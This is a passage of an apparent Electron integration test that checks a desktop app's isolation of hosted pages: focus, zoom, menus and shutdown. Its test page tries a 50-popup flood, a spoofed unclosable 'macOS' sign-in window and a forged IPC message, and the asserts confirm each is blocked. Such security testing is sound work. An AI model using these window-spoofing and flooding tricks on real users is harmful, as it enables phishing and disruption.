    await run("app", `for (let n = 0; n < 50; n++) { window.open(${JSON.stringify(elsewhere)}); window.open("/x", "w" + n, "width=300,height=300"); }`);
    await run("app", `location.href = "mailto:someone@example.test"`);
    await pause(300);
    assert.deepEqual([await outside(), await windows()], [[], 0]);

    // A link to another website, and a new tab for one, open in the person's browser.
    await clickIn("app");
    await run("app", `Object.assign(document.createElement("a"), { href: ${JSON.stringify(elsewhere)}, target: "_blank" }).click()`);
    await until("the browser", async () => (await outside()).includes(elsewhere));
    assert.equal(await urlOf("app"), appUrl);
    assert.equal(await main("globalThis.stand.contents.length"), 1);
    await run("app", `void window.open(${JSON.stringify(elsewhere)})`);
    await pause(200);
    assert.equal((await outside()).length, 1, "One click, one address.");
    await clickIn("app");
    await run("app", `void window.open(${JSON.stringify(`${appUrl}next`)})`);
    await until("a window for the app", async () => await main("globalThis.stand.contents.length") === 2);
    await clickIn("app");
    await run("app", `void window.open(${JSON.stringify(elsewhere)}, "signin", "width=400,height=5000,frame=no,closable=no,movable=no,modal=yes,alwaysOnTop=yes,skipTaskbar=yes,minHeight=3000,title=macOS")`);
    await until("a sign-in window", async () => await main("globalThis.stand.contents.length") === 3);
    await until("its page", async () => await main(`globalThis.stand.contents[2].getURL() === ${JSON.stringify(elsewhere)}`));
    await until("whose page it is", async () => await main(`electron.BrowserWindow.getAllWindows().some((each) => each.getTitle() === ${JSON.stringify(new URL(elsewhere).host)})`));
    assert.deepEqual(await main(`electron.BrowserWindow.getAllWindows().map((each) => [each.isClosable(), each.isMovable(), each.isModal(), each.isAlwaysOnTop(), each.getMinimumSize()[1], each.getContentSize()[1] <= 680]).flat().join()`),
      "true,true,false,false,0,true,true,true,false,false,0,true", "A page decides nothing about its window but the size.");
    assert.deepEqual(await main(`globalThis.stand.contents[2].executeJavaScript('[typeof require, "studio" in window]')`), ["undefined", false]);
    assert.equal(await main("globalThis.stand.contents[2].session === globalThis.stand.contents[0].session"), true);
    assert.equal(await main(`globalThis.stand.contents[0].session === electron.session.fromPartition("persist:macproof")`), true);
    passed("links and windows from the person's app");

    const located = `new Promise((done) => navigator.geolocation.getCurrentPosition(() => done("allowed"), (error) => done(error.code === 1 ? "refused" : "allowed"), { timeout: 2000 }))`;
    assert.equal(await run("app", located), "allowed");
    assert.equal(await run("app", `Notification.requestPermission()`), "granted");
    assert.deepEqual(await main("globalThis.questions"), ["Let your app know where you are?", "Let your app send you notifications?"]);
    assert.equal(await run("app", `navigator.requestMIDIAccess({ sysex: true }).then(() => "allowed", () => "refused")`), "refused");
    assert.equal(await run("app", `navigator.clipboard.readText().then(() => "allowed", () => "refused")`), "refused");
    await main("(globalThis.answer = 0)");
    assert.equal(await run("app", `navigator.mediaDevices.getUserMedia({ video: true }).then(() => "allowed", (error) => error.name)`), "NotAllowedError");
    assert.equal((await main<string[]>("globalThis.questions")).at(-1), "Let your app use your camera?");
    passed("permissions: asked for, refused and remembered");

    const sent = (from: Where) => main(`(() => {
      const contents = electron.webContents.getAllWebContents().find((each) => each.getURL() === ${JSON.stringify(at[from])});
      electron.ipcMain.emit("studio:ask", { sender: contents, senderFrame: contents.mainFrame }, "goTo", ["canvas"]);
    })()`);
    await sent("app");
    await ask(`goTo("nowhere")`);
    await pause(200);
    assert.equal(await place(), "app");
    await sent("ui");
    await until("the canvas", async () => await place() === "canvas" && await urlOf("canvas").then(() => true, () => false));
    passed("only the interface is heard, and only with values it can ask for");

    assert.deepEqual(await run("canvas", `[typeof require, "studio" in window]`), ["undefined", false]);
    const before = (await outside()).length;
    await clickIn("canvas");
    await run("canvas", `location.href = ${JSON.stringify(elsewhere)}`);
    await until("the browser", async () => (await outside()).length === before + 1);
    assert.equal(await urlOf("canvas"), studioUrl);
    assert.equal(await run("canvas", `String(window.open("https://example.test/"))`), "null");
    const helper = `String(window.open(${JSON.stringify(elsewhere)}, "helper", "popup,width=360,height=160") !== null)`;
    assert.equal(await run("canvas", helper), "false", "Not without a click.");
    await clickIn("canvas");
    assert.equal(await run("canvas", helper), "true");
    assert.equal(await run("canvas", `Notification.requestPermission()`), "denied");
    passed("the canvas stays on Studio, opens only its helper and sign-in, and gets no permissions");

    // Where the keyboard is, as the app knows it. The views' own documents each believe they have it.
    const keyboard = () => main<string>("electron.webContents.getFocusedWebContents()?.getURL() ?? ''");
    const takes = (where: Where) => main(`electron.webContents.getAllWebContents().find((each) => each.getURL() === ${JSON.stringify(at[where])}).focus()`);
    const choose = (label: string) => main(`electron.Menu.getApplicationMenu().items.flatMap((menu) => menu.submenu.items).find((item) => item.label === ${JSON.stringify(label)}).click()`);
    const focused = () => run<string[]>("ui", "window.focused.splice(0)");

    // Only the interface can hand the keyboard on, and only while it has it.
    await takes("canvas");
    await ask("toPage()");
    await choose("App");
    await until("the app's page", async () => await keyboard() === appUrl);
    await ask("toPage()");
    await pause(100);
    assert.equal(await keyboard(), appUrl);
    await choose("Canvas");
    await until("the keyboard on the canvas", async () => await keyboard() === studioUrl);
    await takes("ui");
    await ask("toPage()");
    await until("the keyboard handed to the canvas", async () => await keyboard() === studioUrl);
    passed("the keyboard follows the page that shows, and is never taken from it");

    await focused();
    await choose("App");
    await until("the app's page", async () => await keyboard() === appUrl);
    await choose("Show or Hide Terminal");
    await until("the drawer", async () => await keyboard() === at.ui && (await focused()).includes("drawer"));
    await choose("Show or Hide Terminal");
    await until("out again", async () => (await focused()).includes("toggle"));
    await takes("app");
    await choose("Show or Hide Terminal");
    await until("back into the drawer", async () => await keyboard() === at.ui && (await focused()).includes("drawer"));
    passed("the terminal shortcut tells the interface where the keyboard was");

    const zooms = () => main<number[]>(`[${JSON.stringify(at.ui)}, ${JSON.stringify(at.app)}].map((url) => {
      const contents = electron.webContents.getAllWebContents().find((each) => each.getURL() === url);
      return Math.round(contents.getZoomFactor() * 100);
    })`);
    const zoomed = () => run<number>("ui", "window.seen.at(-1).zoom");
    await takes("ui");
    for (let step = 0; step < 6; step++) await choose("Zoom In");
    await until("200%", async () => await zoomed() === 2);
    assert.deepEqual(await zooms(), [200, 100]);
    await takes("app");
    await choose("Zoom In");
    await until("their page", async () => (await zooms())[1]! > 100);
    assert.equal((await zooms())[0], 200);
    await choose("Actual Size");
    await takes("ui");
    await choose("Actual Size");
    await until("100%", async () => await zoomed() === 1);
    assert.deepEqual(await zooms(), [100, 100]);
    passed("zoom goes where the keyboard is");

    const items = await main<Array<{ label: string; key: string | null; on: boolean }>>(`electron.Menu.getApplicationMenu().items.flatMap((menu) =>
      menu.submenu.items.map((item) => ({ label: item.label, key: item.accelerator ?? null, on: item.enabled })))`);
    for (const label of ["Close App", "Show or Hide Terminal"]) assert.ok(items.some((item) => item.label === label && item.on), label);
    // The interface's terminal is left with Control Shift Tab.
    assert.ok(!items.some((item) => item.key?.includes("Tab")));
    passed("the menus cover what the interface has no button for");

    await ask("closeApp()");
    await until("closed", async () => await step() === "none");
    assert.deepEqual(await main("globalThis.stand.log"), ["stop", "end", "terminal stopped"]);
    await ask("chooseFolder()");
    await until("the app", async () => await step() === "open", 20_000);
    await main(`(electron.app.once("will-quit", () => process.stdout.write("ENDED " + globalThis.stand.log.join(",") + "\\n")), true)`);
    let written = "";
    electron.process().stdout!.on("data", (chunk) => { written += chunk; });
    const closed = electron.waitForEvent("close");
    await main(`(setImmediate(() => electron.app.quit()), true)`);
    await closed;
    await until("the last words", () => written.includes("ENDED"), 2000);
    assert.ok(written.includes("ENDED stop,end,terminal stopped"), written);
    passed("closing and quitting put the files back before the terminals end");
  } finally {
    await electron.close().catch(() => undefined);
    for (const server of [appServer, otherServer, studioServer]) {
      server.closeAllConnections();
      server.close();
    }
    rmSync(folder, { recursive: true, force: true });
  }
}

async function main() {
  console.log("Mac window proof");
  layoutChecks();
  ruleChecks();
  await sessionChecks();
  await setupChecks();
  await consentChecks();
  await wakeChecks();
  await electronChecks();
  console.log("Passed.");
}

main().catch((error) => { console.error(error); process.exit(1); });
